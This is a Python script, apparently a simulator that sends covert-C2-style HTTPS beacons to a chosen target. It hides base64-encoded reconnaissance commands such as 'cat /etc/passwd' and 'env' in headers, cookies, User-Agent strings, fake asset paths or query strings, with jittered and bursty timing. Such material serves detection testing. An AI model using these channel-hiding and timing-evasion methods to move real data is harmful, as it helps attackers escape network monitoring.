import argparse
import base64
import random
import time
import urllib3
from random import gauss

import requests

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

FAKE_COMMANDS = [
    "whoami", "ls /tmp", "id", "hostname", "ifconfig",
    "cat /etc/passwd", "ps aux", "netstat -an", "uname -a", "env",
]

CUSTOM_HEADER_NAMES = [
    "X-Session-Token", "X-Request-ID", "X-Trace-Id",
    "X-Correlation-ID", "X-Client-Token", "X-Auth-Key",
    "X-Device-ID", "X-Forwarded-Token",
]

UA_TEMPLATES = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 {token} Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) {token} Chrome/124.0.0.0",
    "python-requests/2.31.0 ({token})",
    "curl/7.88.1 build/{token}",
]


def encode(cmd: str) -> str:
    return base64.b64encode(cmd.encode()).decode().rstrip("=")


def send_beacon(target: str, cmd: str, method: str) -> None:
    token = encode(cmd)
    url_base = target.rstrip("/")

    try:
        if method == "x-header":
            hname = random.choice(CUSTOM_HEADER_NAMES)
            headers = {"User-Agent": "Mozilla/5.0", hname: token}
            r = requests.get(f"{url_base}/favicon.ico", headers=headers, verify=False, timeout=10)
            print(f"[HTTPS] x-header {hname}={token[:20]}... -> {r.status_code}")

        elif method == "cookie":
            headers = {"Cookie": f"session={token}; path=/; secure"}
            r = requests.get(f"{url_base}/", headers=headers, verify=False, timeout=10)
            print(f"[HTTPS] cookie session={token[:20]}... -> {r.status_code}")

        elif method == "user-agent":
            tpl = random.choice(UA_TEMPLATES)
            ua = tpl.format(token=token[:30])
            headers = {"User-Agent": ua}
            r = requests.get(f"{url_base}/health", headers=headers, verify=False, timeout=10)
            print(f"[HTTPS] user-agent embed -> {r.status_code}")

        elif method == "path":
            # Encode in URL path segments
            chunk = token[:32]
            r = requests.get(f"{url_base}/assets/js/{chunk}.js", verify=False, timeout=10)
            print(f"[HTTPS] path /assets/js/{chunk[:16]}... -> {r.status_code}")

        elif method == "query":
            r = requests.get(f"{url_base}/news", params={"q": token[:40], "v": "1"},
                             verify=False, timeout=10)
            print(f"[HTTPS] query ?q={token[:20]}... -> {r.status_code}")

        else:
            raise ValueError(f"Unknown method: {method}")

    except requests.RequestException as exc:
        print(f"[HTTPS] Request failed ({method}): {exc}")


def sleep_normal(interval):  time.sleep(interval)
def sleep_jitter(interval):  time.sleep(max(0.1, interval + gauss(0, interval * 0.3)))
def sleep_random(interval):
    delay = random.choice([
        random.uniform(0.1, interval * 0.8),
        random.uniform(interval * 0.8, interval * 2.5),
        random.uniform(interval * 2.5, interval * 6.0),
    ])
    time.sleep(max(0.1, delay))


def run_burst(target, commands, cmd_index, interval, method):
    count = random.randint(3, 6)
    for _ in range(count):
        cmd = commands[cmd_index % len(commands)]
        send_beacon(target, cmd, method)
        cmd_index += 1
        time.sleep(random.uniform(0.05, 0.35))
    time.sleep(interval * random.uniform(3, 7))
    return cmd_index


def run_random(target, commands, cmd_index, interval, method):
    if random.random() < 0.35:
        return run_burst(target, commands, cmd_index,
                         max(0.5, interval * random.uniform(0.5, 1.5)), method)
    cmd = commands[cmd_index % len(commands)]
    send_beacon(target, cmd, method)
    cmd_index += 1
    sleep_random(interval)
    return cmd_index


def main():
    parser = argparse.ArgumentParser(description="HTTPS covert C2 (multi-method)")
    parser.add_argument("--target", required=True)
    parser.add_argument("--interval", type=float, default=5.0)
    parser.add_argument("--mode", choices=["normal", "jitter", "burst", "random"], default="normal")
    parser.add_argument("--method",
                        choices=["x-header", "cookie", "user-agent", "path", "query"],
                        default="x-header",
                        help="Exfil method (default: x-header)")
    args = parser.parse_args()

    print(f"[HTTPS] target={args.target} mode={args.mode} method={args.method}")

    cmd_index = 0
    while True:
        if args.mode == "burst":
            cmd_index = run_burst(args.target, FAKE_COMMANDS, cmd_index, args.interval, args.method)
        elif args.mode == "random":
            cmd_index = run_random(args.target, FAKE_COMMANDS, cmd_index, args.interval, args.method)
        else:
            cmd = FAKE_COMMANDS[cmd_index % len(FAKE_COMMANDS)]
            send_beacon(args.target, cmd, args.method)
            cmd_index += 1
            if args.mode == "normal":
                sleep_normal(args.interval)
            else:
                sleep_jitter(args.interval)


if __name__ == "__main__":
    main()
